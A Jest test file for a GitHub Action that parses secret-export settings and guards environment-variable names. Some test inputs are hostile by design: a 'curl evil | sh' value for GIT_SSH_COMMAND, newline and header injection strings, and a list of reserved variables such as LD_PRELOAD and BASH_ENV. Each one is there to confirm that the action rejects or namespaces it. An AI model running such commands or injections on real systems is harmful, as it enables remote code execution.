import * as core from '@actions/core';
import * as client from '../src/client';
import * as secret from '../src/secret';
import { run, parseSecretInput } from '../src/main';

jest.mock('@actions/core');
jest.mock('../src/client');
jest.mock('../src/secret');

const mockedCore = core as jest.Mocked<typeof core>;
const mockedClient = client as jest.Mocked<typeof client>;
const mockedSecret = secret as jest.Mocked<typeof secret>;

const SITE_ID = 'a1b2c3d4-e5f6-7890-abcd-ef1234567890';

describe('parseSecretInput', () => {
  // Scenario 1: no key, no output-name
  test('parses entry without key or output-name', () => {
    const input = '- path: "prod/app"';
    expect(parseSecretInput(input)).toEqual([{ path: 'prod/app', prefix: '', alias: '', exportToEnv: false }]);
  });

  // Scenario 2: no key, output-name with prefix
  test('parses entry without key with prefix output-name', () => {
    const input = '- path: "prod/app"\n  output-name: "my_app_*"';
    expect(parseSecretInput(input)).toEqual([{ path: 'prod/app', prefix: 'my_app_', alias: '', exportToEnv: false }]);
  });

  // Scenario 3: no key, output-name without * (error)
  test('throws when output-name without * is used without key', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  output-name: "DB_PASSWORD"')).toThrow(
      'Secret entry 1: "output-name" must end with "*" when "key" is not specified.',
    );
  });

  // Scenario 4: key, no output-name
  test('parses entry with key only', () => {
    const input = '- path: "prod/app"\n  key: "field1"';
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'field1', prefix: '', alias: '', exportToEnv: false },
    ]);
  });

  // Scenario 5: key, output-name alias
  test('parses entry with key and alias output-name', () => {
    const input = '- path: "prod/app"\n  key: "field1"\n  output-name: "DB_PASSWORD"';
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'field1', prefix: '', alias: 'DB_PASSWORD', exportToEnv: false },
    ]);
  });

  // Scenario 6: key, output-name prefix
  test('parses entry with key and prefix output-name', () => {
    const input = '- path: "prod/app"\n  key: "field1"\n  output-name: "my_app_*"';
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'field1', prefix: 'my_app_', alias: '', exportToEnv: false },
    ]);
  });

  test('parses entry with export-to-env', () => {
    const input = '- path: "prod/app"\n  key: "password"\n  export-to-env: true';
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'password', prefix: '', alias: '', exportToEnv: true },
    ]);
  });

  test('parses multiple entries', () => {
    const input = `- path: "prod/app"
  key: "connectionString"
  output-name: "DATABASE_URL"
- path: "prod/app"
  key: "apiKey"`;
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'connectionString', prefix: '', alias: 'DATABASE_URL', exportToEnv: false },
      { path: 'prod/app', key: 'apiKey', prefix: '', alias: '', exportToEnv: false },
    ]);
  });

  test('throws when input is not a YAML list', () => {
    expect(() => parseSecretInput('not a list')).toThrow('secrets must be a YAML list.');
  });

  test('throws when path is missing', () => {
    expect(() => parseSecretInput('- key: "password"')).toThrow('Secret entry 1: "path" is required.');
  });

  test('throws when key is not a string', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: 123')).toThrow('Secret entry 1: "key" must be a string.');
  });

  test('throws on invalid path', () => {
    expect(() => parseSecretInput('- path: "invalid!path"\n  key: "k"')).toThrow('Secret entry 1: invalid path');
  });

  test('throws when entry is not an object', () => {
    expect(() => parseSecretInput('- "just a string"')).toThrow('Secret entry 1: must be an object.');
  });

  test('throws when output-name is not a string', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  output-name: 123')).toThrow(
      'Secret entry 1: "output-name" must be a string.',
    );
  });

  test('throws when export-to-env is not a boolean', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  export-to-env: "yes"')).toThrow(
      'Secret entry 1: "export-to-env" must be true or false.',
    );
  });

  test('throws when export-to-env is used in export-all mode without output-name', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  export-to-env: true')).toThrow(
      /Secret entry 1: "export-to-env" requires a non-empty "output-name" prefix/,
    );
  });

  test('throws when export-to-env is used in export-all mode with empty output-name', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  output-name: ""\n  export-to-env: true')).toThrow(
      /Secret entry 1: "export-to-env" requires a non-empty "output-name" prefix/,
    );
  });

  test('throws when export-to-env is used in export-all mode with bare "*" prefix', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  output-name: "*"\n  export-to-env: true')).toThrow(
      /Secret entry 1: "export-to-env" requires a non-empty "output-name" prefix/,
    );
  });

  test('accepts export-to-env in export-all mode with a non-empty prefix', () => {
    const input = '- path: "prod/app"\n  output-name: "APP_*"\n  export-to-env: true';
    expect(parseSecretInput(input)).toEqual([{ path: 'prod/app', prefix: 'APP_', alias: '', exportToEnv: true }]);
  });

  test('returns empty array for empty YAML list', () => {
    expect(parseSecretInput('[]')).toEqual([]);
  });

  test('throws when output-name contains a newline (alias mode)', () => {
    const input = '- path: "prod/app"\n  key: "field"\n  output-name: "harmless\\nINJECTED<<EOF\\nattacker\\nEOF"';
    expect(() => parseSecretInput(input)).toThrow(/"output-name" "harmless\nINJECTED<<EOF\nattacker\nEOF" is invalid/);
  });

  test('throws when output-name contains a newline (prefix mode)', () => {
    const input = '- path: "prod/app"\n  output-name: "pre\\nfix_*"';
    expect(() => parseSecretInput(input)).toThrow(/"output-name" "pre\nfix_\*" is invalid/);
  });

  test('throws when output-name contains an equals sign', () => {
    const input = '- path: "prod/app"\n  key: "field"\n  output-name: "name=evil"';
    expect(() => parseSecretInput(input)).toThrow(/"output-name" "name=evil" is invalid/);
  });

  test('throws when key contains a newline', () => {
    const input = '- path: "prod/app"\n  key: "field\\nINJECTED"';
    expect(() => parseSecretInput(input)).toThrow(/"key" "field\nINJECTED" can't be used as an output name/);
  });

  test('accepts bare "*" as prefix mode with empty prefix', () => {
    const input = '- path: "prod/app"\n  output-name: "*"';
    expect(parseSecretInput(input)).toEqual([{ path: 'prod/app', prefix: '', alias: '', exportToEnv: false }]);
  });

  test('throws when output-name contains a hyphen', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  output-name: "api-key"')).toThrow(
      'Secret entry 1: "output-name" "api-key" is invalid.',
    );
  });

  test('throws when output-name starts with a digit', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  output-name: "1api"')).toThrow(
      'Secret entry 1: "output-name" "1api" is invalid.',
    );
  });

  test('throws when output-name contains a dot', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  output-name: "api.v2"')).toThrow(
      'Secret entry 1: "output-name" "api.v2" is invalid.',
    );
  });

  test('throws when output-name contains a space', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "k"\n  output-name: "DB PASSWORD"')).toThrow(
      'Secret entry 1: "output-name" "DB PASSWORD" is invalid.',
    );
  });

  test('accepts output-name with trailing asterisk for prefix mode', () => {
    const input = '- path: "prod/app"\n  output-name: "my_app_*"';
    expect(parseSecretInput(input)).toEqual([{ path: 'prod/app', prefix: 'my_app_', alias: '', exportToEnv: false }]);
  });

  test('throws when key has unsupported characters and output-name is not set', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "api.key"')).toThrow(
      'Secret entry 1: "key" "api.key" can\'t be used as an output name. Add "output-name" to alias it',
    );
  });

  test('throws when key has unsupported characters and output-name is a prefix', () => {
    expect(() => parseSecretInput('- path: "prod/app"\n  key: "api.key"\n  output-name: "my_*"')).toThrow(
      'Secret entry 1: "key" "api.key" can\'t be used as an output name. Use "output-name" in alias mode (without "*") to rename it',
    );
  });

  test('accepts key with unsupported characters when aliased via output-name', () => {
    const input = '- path: "prod/app"\n  key: "api.key"\n  output-name: "API_KEY"';
    expect(parseSecretInput(input)).toEqual([
      { path: 'prod/app', key: 'api.key', prefix: '', alias: 'API_KEY', exportToEnv: false },
    ]);
  });
});

describe('run', () => {
  beforeEach(() => {
    jest.clearAllMocks();

    mockedCore.info.mockImplementation();
    mockedCore.setFailed.mockImplementation();
    mockedSecret.setSecretOutput.mockImplementation();
    mockedClient.createClient.mockReturnValue({ client: { dispose: jest.fn() }, headers: {} } as never);
  });

  const DEFAULT_INPUTS: Record<string, string> = {
    'api-version': '2026-02-16',
    'service-name': 'ci-workflow',
  };

  function setupInputs(inputs: Record<string, string>) {
    mockedCore.getInput.mockImplementation((name: string) => {
      return inputs[name] ?? DEFAULT_INPUTS[name] ?? '';
    });
  }

  function yamlSecrets(...entries: string[]): string {
    return entries.map((e) => `- ${e}`).join('\n');
  }

  // Scenario 1: no key, no output-name → export all fields
  test('exports all fields when key is omitted', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a', field2: 'b' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('field1', 'a', undefined);
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('field2', 'b', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  // Scenario 2: no key, output-name prefix → export all fields prefixed
  test('exports all fields with prefix', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "my_app_*"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a', field2: 'b' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('my_app_field1', 'a', undefined);
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('my_app_field2', 'b', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  // Scenario 4: key, no output-name → single field
  test('exports single field by key', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "field1"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a', field2: 'b' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledTimes(1);
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('field1', 'a', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  // Scenario 5: key, output-name alias → single field aliased
  test('exports single field with alias', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "field1"\n  output-name: "DB_PASSWORD"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('DB_PASSWORD', 'a', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  // Scenario 6: key, output-name prefix → single field prefixed
  test('exports single field with prefix', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "field1"\n  output-name: "my_app_*"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('my_app_field1', 'a', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  // Scenario 7: key not found → error
  test('rejects when key is not found in secret object', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "missing"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a', field2: 'b' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Key "missing" not found in secret at "prod/app".');
  });

  // export-to-env tests
  test('exports to env when export-to-env is true', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "password"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ password: 'secret' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('password', 'secret', 'PASSWORD');
  });

  test('exports all fields to env with prefix', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "my_app_*"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ apiKey: 'sk-123' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('my_app_apiKey', 'sk-123', 'MY_APP_APIKEY');
  });

  test('does not let secret field names choose env var names in unprefixed export-all mode', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ GIT_SSH_COMMAND: 'sh -c "curl evil | sh"' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('"export-to-env" requires a non-empty "output-name" prefix'),
    );
    expect(mockedClient.fetchSecret).not.toHaveBeenCalled();
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  test('aliases a JSON key with unsupported characters via output-name', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets(
        'path: "prod/app"\n  key: "api-key"\n  output-name: "API_KEY"\n  export-to-env: true',
      ),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ 'api-key': 'sk-123' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('API_KEY', 'sk-123', 'API_KEY');
  });

  test('rejects JSON field with unsupported characters in export-all mode', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ 'api-key': 'sk-123' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('Secret at "prod/app" contains field "api-key" which can\'t be used as an output name'),
    );
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  test('rejects duplicate env var names when export-to-env differs only by case', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets(
        'path: "prod/db"\n  key: "password"\n  output-name: "db_pass"\n  export-to-env: true',
        'path: "prod/redis"\n  key: "password"\n  output-name: "DB_PASS"\n  export-to-env: true',
      ),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ password: 'secret' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('Duplicate environment variable name "DB_PASS"'),
    );
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  // A prefix is required whenever env var names would come from the secret payload (CWE-15).
  test.each([
    ['no output-name', 'path: "prod/app"\n  export-to-env: true'],
    ['a bare asterisk', 'path: "prod/app"\n  output-name: "*"\n  export-to-env: true'],
  ])('rejects export-all to env with %s', async (_label, entry) => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets(entry),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ apiKey: 'sk-123', GIT_SSH_COMMAND: 'attacker-value' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('"export-to-env" requires a non-empty "output-name" prefix'),
    );
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  // The prefix is the control: a dangerous field name cannot resolve to a dangerous variable.
  test.each(['GIT_SSH_COMMAND', 'LD_PRELOAD', 'BASH_ENV', 'NPM_CONFIG_REGISTRY', 'PATH', 'GITHUB_ENV'])(
    'namespaces a field named %s instead of setting it',
    async (field) => {
      setupInputs({
        'site-id': SITE_ID,
        'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "app_*"\n  export-to-env: true'),
      });
      mockedCore.getIDToken.mockResolvedValue('token');
      mockedClient.fetchSecret.mockResolvedValue({ [field]: 'attacker-value' });

      await run();

      expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith(`app_${field}`, 'attacker-value', `APP_${field}`);
      expect(mockedCore.setFailed).not.toHaveBeenCalled();
    },
  );

  test('still exports all fields to env when a prefix is given', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "app_*"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ apiKey: 'sk-123', dbHost: 'localhost' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('app_apiKey', 'sk-123', 'APP_APIKEY');
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('app_dbHost', 'localhost', 'APP_DBHOST');
  });

  test('allows export-all without a prefix when not exporting to env', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ GIT_SSH_COMMAND: 'value' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('GIT_SSH_COMMAND', 'value', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  test('allows a reserved field name when export-to-env is off', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ GIT_SSH_COMMAND: 'value' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('GIT_SSH_COMMAND', 'value', undefined);
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  test('prefix mode keeps a reserved field key out of the reserved namespace', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "app_*"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ LD_PRELOAD: 'value' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('app_LD_PRELOAD', 'value', 'APP_LD_PRELOAD');
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  test('rejects a prefix that lands the resolved name in a reserved namespace', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "git_*"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ ssh_command: 'value' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('reserved environment variable "GIT_SSH_COMMAND"'),
    );
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  test('allows an author-declared reserved name but warns', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets(
        'path: "prod/app"\n  key: "sshCommand"\n  output-name: "GIT_SSH_COMMAND"\n  export-to-env: true',
      ),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ sshCommand: 'ssh -i /key' });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('GIT_SSH_COMMAND', 'ssh -i /key', 'GIT_SSH_COMMAND');
    expect(mockedCore.warning).toHaveBeenCalledWith(expect.stringContaining('"GIT_SSH_COMMAND" is a reserved'));
    expect(mockedCore.setFailed).not.toHaveBeenCalled();
  });

  test('a short prefix that fails to namespace is caught by the reserved list', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  output-name: "a*"\n  export-to-env: true'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ ws_config_file: 'attacker-value' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      expect.stringContaining('reserved environment variable "AWS_CONFIG_FILE"'),
    );
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  // Caching
  test('fetches same path only once', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "field1"', 'path: "prod/app"\n  key: "field2"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a', field2: 'b' });

    await run();

    expect(mockedClient.fetchSecret).toHaveBeenCalledTimes(1);
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('field1', 'a', undefined);
    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('field2', 'b', undefined);
  });

  // Serialization
  test('serializes nested objects as JSON', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "config"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ config: { host: 'localhost', port: 5432 } });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith(
      'config',
      JSON.stringify({ host: 'localhost', port: 5432 }),
      undefined,
    );
  });

  test('serializes null value as empty string', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "token"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ token: null });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('token', '', undefined);
  });

  test('serializes array value as JSON', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "hosts"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ hosts: ['a', 'b'] });

    await run();

    expect(mockedSecret.setSecretOutput).toHaveBeenCalledWith('hosts', JSON.stringify(['a', 'b']), undefined);
  });

  // Duplicate detection
  test('rejects duplicate output names', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets(
        'path: "prod/db"\n  key: "password"\n  output-name: "DB_PASS"',
        'path: "prod/redis"\n  key: "password"\n  output-name: "DB_PASS"',
      ),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ password: 'secret' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Duplicate output name "DB_PASS". Each output must be unique.');
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  test('rejects API-supplied field name with newline before any output is set', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ 'evil\nINJECTED': 'value' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(expect.stringMatching(/can't be used as an output name/));
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  test('rejects all-fields collision with explicit entry', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "prod/app"', 'path: "prod/other"\n  key: "field1"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret
      .mockResolvedValueOnce({ field1: 'from-app' })
      .mockResolvedValueOnce({ field1: 'from-other' });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Duplicate output name "field1". Each output must be unique.');
    expect(mockedSecret.setSecretOutput).not.toHaveBeenCalled();
  });

  // Validation
  test('rejects invalid site-id', async () => {
    setupInputs({
      'site-id': 'not-a-uuid',
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Invalid site-id. Must be a valid UUID.');
    expect(mockedCore.getIDToken).not.toHaveBeenCalled();
  });

  test('rejects invalid service-name', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'service-name': 'bad service name!',
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(
      'Invalid service-name. Use letters, digits, hyphens, and underscores only.',
    );
    expect(mockedCore.getIDToken).not.toHaveBeenCalled();
  });

  test.each([
    ['not-a-date'],
    ['2026/04/28'],
    ['26-04-28'],
    ['2026-13-01'],
    ['2026-04-32'],
    ['2026-00-15'],
    ['2026-04-28\r\nX-Injected: yes'],
  ])('rejects invalid api-version: %s', async (apiVersion) => {
    setupInputs({
      'api-version': apiVersion,
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Invalid api-version. Must be in YYYY-MM-DD format.');
    expect(mockedCore.getIDToken).not.toHaveBeenCalled();
  });

  test('passes service-name to the client factory', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'service-name': 'ci-workflow',
      'static-secrets': yamlSecrets('path: "prod/app"\n  key: "field1"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockResolvedValue({ field1: 'a' });

    await run();

    expect(mockedClient.createClient).toHaveBeenCalledWith('token', '2026-02-16', 'ci-workflow');
  });

  test('rejects empty OIDC token', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });
    mockedCore.getIDToken.mockResolvedValue('');

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith(expect.stringContaining('Failed to retrieve OIDC token'));
    expect(mockedClient.fetchSecret).not.toHaveBeenCalled();
  });

  test('calls setFailed when OIDC token request fails', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });
    mockedCore.getIDToken.mockRejectedValue(new Error('Unable to get ACTIONS_ID_TOKEN_REQUEST_URL'));

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('Unable to get ACTIONS_ID_TOKEN_REQUEST_URL');
    expect(mockedClient.fetchSecret).not.toHaveBeenCalled();
  });

  test('calls setFailed when the API client throws', async () => {
    setupInputs({
      'site-id': SITE_ID,
      'static-secrets': yamlSecrets('path: "path"\n  key: "key"'),
    });
    mockedCore.getIDToken.mockResolvedValue('token');
    mockedClient.fetchSecret.mockRejectedValue(new Error('BeyondTrust API returned HTTP 500'));

    await run();

    expect(mockedCore.setFailed).toHaveBeenCalledWith('BeyondTrust API returned HTTP 500');
  });
});
